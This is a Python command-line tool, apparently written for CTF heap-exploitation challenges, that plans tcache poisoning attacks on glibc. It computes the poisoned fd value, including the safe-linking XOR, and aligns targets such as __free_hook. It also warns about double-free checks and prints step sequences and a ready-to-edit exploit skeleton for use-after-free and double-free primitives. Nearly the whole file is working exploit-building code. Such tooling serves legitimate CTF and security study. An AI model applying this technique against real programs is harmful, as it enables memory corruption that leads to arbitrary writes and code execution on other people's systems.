#!/usr/bin/env python3
"""tcache poisoning 规划器：算出往 fd 里写什么、按什么顺序操作。

难点从来不是"写 fd"，而是三件事：
  1. glibc >= 2.32 的 safe-linking：fd 要写成 target ^ (chunk_addr >> 12)，需要堆地址
  2. target 必须满足 glibc 的对齐检查（16 字节），否则 malloc 直接抛 "unaligned tcache chunk"
  3. 不同原语（UAF 可编辑 / 双写 / 只有 add+free）对应的操作顺序不同

用法:
  # 目标用符号 + 泄漏算（内部复用 libc_resolve 的推导）
  python3 tcache_plan.py --symbol __free_hook --libc ./libc-2.27.so --leak puts=0x7f... --size 0x20

  # 直接给地址
  python3 tcache_plan.py --target 0x7f2a3c7ed8e8 --size 0x20 --glibc 2.27

  # 开 safe-linking 且已知 chunk 地址
  python3 tcache_plan.py --target 0x7f... --size 0x20 --glibc 2.39 --chunk-addr 0x5555555592a0
"""
from __future__ import annotations

import argparse
import json
import re
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
sys.path.insert(0, str(Path(__file__).resolve().parent.parent))

from libc_resolve import norm_path, parse_leaks, resolve  # noqa: E402

ALIGN = 16
TCACHE_MAX = 0x410


def glibc_tuple(ver: str) -> tuple[int, int]:
    m = re.match(r"(\d+)\.(\d+)", ver)
    return (int(m.group(1)), int(m.group(2))) if m else (0, 0)


def safe_linking_on(ver: str) -> bool:
    return glibc_tuple(ver) >= (2, 32)


def chunk_from_size(size: int) -> int:
    """请求大小 -> chunk 大小（含 8 字节头，16 对齐，最小 0x20）。"""
    return max(0x20, (size + 8 + ALIGN - 1) // ALIGN * ALIGN)


def plan_poison(target: int, size: int, glibc: str, chunk_addr: int | None,
                mode: str, chunk_size: int | None = None) -> dict:
    chunk = chunk_size if chunk_size else chunk_from_size(size)
    on = safe_linking_on(glibc)
    warnings: list[str] = []
    errors: list[str] = []

    # glibc 的 aligned_OK 检查：返回指针必须 16 字节对齐，否则 malloc 报
    # "unaligned tcache chunk detected"。__free_hook 这类符号常常是 8 对齐，
    # 必须下移到对齐地址，并在写入时整体后移（write_offset）。
    raw_target = target
    write_offset = 0
    if target % ALIGN:
        target -= target % ALIGN
        write_offset = raw_target - target
        warnings.append(
            f"目标 0x{raw_target:x} 未 16 对齐，已下移到 0x{target:x}；"
            f"你的 payload 需要整体后移 {write_offset} 字节（写到 0x{raw_target:x}）")
    if chunk > TCACHE_MAX:
        errors.append(f"chunk 0x{chunk:x} 超过 tcache 上限 0x{TCACHE_MAX:x}，会走 fastbin/smallbin")

    fd = None
    if on:
        if chunk_addr is None:
            warnings.append("开启 safe-linking：fd = target ^ (chunk_addr >> 12)，"
                            "必须提供 --chunk-addr（通常来自堆泄漏）")
        else:
            if chunk_addr % ALIGN:
                errors.append(f"chunk_addr 0x{chunk_addr:x} 未对齐，疑似泄漏值有误")
            fd = target ^ (chunk_addr >> 12)
    else:
        fd = target

    # 双释放不是万能的：2.29 起有 tcache key 校验；Ubuntu 还把它回植到了 2.27/2.31
    if mode == "dup" and glibc_tuple(glibc) >= (2, 29):
        warnings.append(f"glibc {glibc} 的 tcache 有 key 校验，直接 del 两次会 "
                        f"'double free detected'；需要先泄漏 key 或改走 fastbin dup")
    if mode == "dup" and glibc_tuple(glibc) in ((2, 27), (2, 31)):
        warnings.append(f"Ubuntu 打包的 {glibc} 也带双释放检测（2.27 为回植，实测触发过），"
                        "dup 模式同样会失败；只有上游原版 2.27 才允许裸双释放")

    if mode == "uaf":
        steps = [
            f"add({size:#x})            # 分配 chunk A（记下它的内容位置）",
            "free(A)                  # A 进 tcache",
            f"edit(A, p64({hex(fd) if fd is not None else '<FD>'}))"
            "   # 覆盖 fd；只有 UAF/未清指针的原语才能改到已释放的 A",
            f"add({size:#x})            # 第 1 次分配拿回 A，tcache 头变成 target",
            f"add({size:#x})            # 第 2 次分配返回 target -> 写你的 payload",
        ]
    elif mode == "dup":
        steps = [
            f"add({size:#x})  -> A ;  add({size:#x}) -> B",
            "free(A); free(B)         # tcache: B -> A",
            f"edit(B, p64({hex(fd) if fd is not None else '<FD>'}))"
            "   # 改 B 的 next 指向 target",
            f"add({size:#x})  -> B     # 第 1 次分配拿 B，head 变成 target",
            f"add({size:#x})  -> target  # 第 2 次分配直接落在 target",
        ]
    else:
        steps = ["未知 mode"]
        errors.append(f"未知 mode: {mode}")

    return {
        "ok": not errors and fd is not None,
        "aligned_target": hex(target),
        "write_offset": write_offset,
        "glibc": glibc,
        "safe_linking": on,
        "chunk_size": hex(chunk),
        "target": hex(raw_target),
        "chunk_addr": hex(chunk_addr) if chunk_addr is not None else None,
        "fd": hex(fd) if fd is not None else None,
        "fd_formula": ("target ^ (chunk_addr >> 12)" if on else "target（2.32 之前是裸指针）"),
        "steps": steps,
        "warnings": warnings,
        "errors": errors,
        "mode": mode,
        "size": size,
        "check": {"target_aligned": target % ALIGN == 0,
                  "chunk_aligned": (chunk_addr % ALIGN == 0) if chunk_addr is not None else None},
    }


def render(p: dict) -> str:
    lines = [f"[tcache] glibc {p['glibc']}  safe-linking={'开' if p['safe_linking'] else '关'}",
             f"[tcache] chunk {p['chunk_size']}  target {p['aligned_target']}"
             + (f"  （原始目标 {p['target']}，后移 {p['write_offset']}）" if p["write_offset"] else ""),
             f"[tcache] fd 公式 {p['fd_formula']}",
             f"[tcache] 要写入 fd = {p['fd']}"]
    chk = p.get("check") or {}
    if chk:
        lines.append(f"[tcache] 校验：target 16 对齐={chk.get('target_aligned')}"
                     + (f"，chunk 对齐={chk.get('chunk_aligned')}" if chk.get("chunk_aligned") is not None else ""))
    lines.append("[tcache] 操作顺序：")
    for i, s in enumerate(p["steps"], 1):
        lines.append(f"   {i}. {s}")
    for w in p["warnings"]:
        lines.append(f"[tcache] 注意：{w}")
    for e in p["errors"]:
        lines.append(f"[tcache] 错误：{e}")
    return "\n".join(lines)


def snippet(p: dict) -> str:
    if p["fd"] is None:
        return "# 缺 fd（safe-linking 需要 chunk 地址），无法生成\n"
    size = p["size"]
    off = p.get("write_offset") or 0
    pad = f"b'P' * {off} + " if off else ""
    head = (f"# tcache poisoning 骨架（glibc {p['glibc']}，mode={p['mode']}）\n"
            f"TARGET = {p['aligned_target']}   # 对齐后的地址（malloc 实际返回这个）\n"
            f"FD     = {p['fd']}\n")
    if p.get("mode") == "dup":
        body = (f"add({size:#x}, b'A')   # A\n"
                f"add({size:#x}, b'B')   # B\n"
                f"free_(0); free_(1)     # tcache: B -> A\n"
                f"edit(1, p64(FD))       # B->next = TARGET\n"
                f"add({size:#x}, b'X')   # 拿回 B\n"
                f"add({size:#x}, {pad}payload)  # 这次落在 TARGET\n")
    else:
        body = (f"add({size:#x}, b'A')   # A\n"
                f"free_(0)               # A 入 tcache\n"
                f"edit(0, p64(FD))       # A->next = TARGET\n"
                f"add({size:#x}, b'X')   # 拿回 A\n"
                f"add({size:#x}, {pad}payload)  # 这次落在 TARGET\n")
    if off:
        body += f"# 注意：原始目标未 16 对齐，payload 前 {off} 字节是填充\n"
    return head + body


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", help="目标地址（如 __free_hook / GOT）")
    ap.add_argument("--symbol", help="目标符号（配合 --libc/--leak 计算地址）")
    ap.add_argument("--libc")
    ap.add_argument("--leak", action="append", default=[])
    ap.add_argument("--size", required=True, help="malloc 请求大小，如 0x20")
    ap.add_argument("--chunk-size", help="直接给 chunk 大小（覆盖 --size 推导）")
    ap.add_argument("--chunk-addr", help="已释放 chunk 的地址（safe-linking 必需）")
    ap.add_argument("--glibc", default="auto", help="目标 glibc 版本，如 2.27 / 2.39；auto 从 libc 读")
    ap.add_argument("--mode", default="uaf", choices=["uaf", "dup"])
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    target = None
    glibc = args.glibc
    if args.symbol:
        if not args.libc or not args.leak:
            print("[tcache] --symbol 需要同时给 --libc 与 --leak")
            return 2
        r = resolve(Path(norm_path(args.libc)).resolve(), parse_leaks(args.leak))
        if not r.get("ok"):
            print(f"[tcache] 泄漏解析失败: {r.get('error')}")
            return 1
        item = r["symbols"].get(args.symbol)
        if not item:
            print(f"[tcache] 该 libc 没有符号 {args.symbol}")
            return 1
        target = int(item["addr"], 16)
        if glibc == "auto":
            glibc = r["version"]
    elif args.target:
        target = int(args.target, 16)
        if glibc == "auto" and args.libc:
            glibc = re.search(rb"release version ([\d.]+)",
                              Path(norm_path(args.libc)).read_bytes()).group(1).decode()
    else:
        print("[tcache] 需要 --target 或 (--symbol + --libc + --leak)")
        return 2

    if glibc == "auto":
        print("[tcache] 需要 --glibc（或用 --libc 让工具自己读版本）")
        return 2

    p = plan_poison(target, int(args.size, 16), glibc,
                    int(args.chunk_addr, 16) if args.chunk_addr else None, args.mode,
                    chunk_size=int(args.chunk_size, 16) if args.chunk_size else None)
    if args.json:
        print(json.dumps(p, ensure_ascii=False, indent=2))
    else:
        print(render(p))
        if p["ok"] and p["fd"] is not None:
            print("\n[tcache] 可直接改成 exp 的骨架：")
            print(snippet(p))
    return 0 if p["ok"] else 1


if __name__ == "__main__":
    raise SystemExit(main())
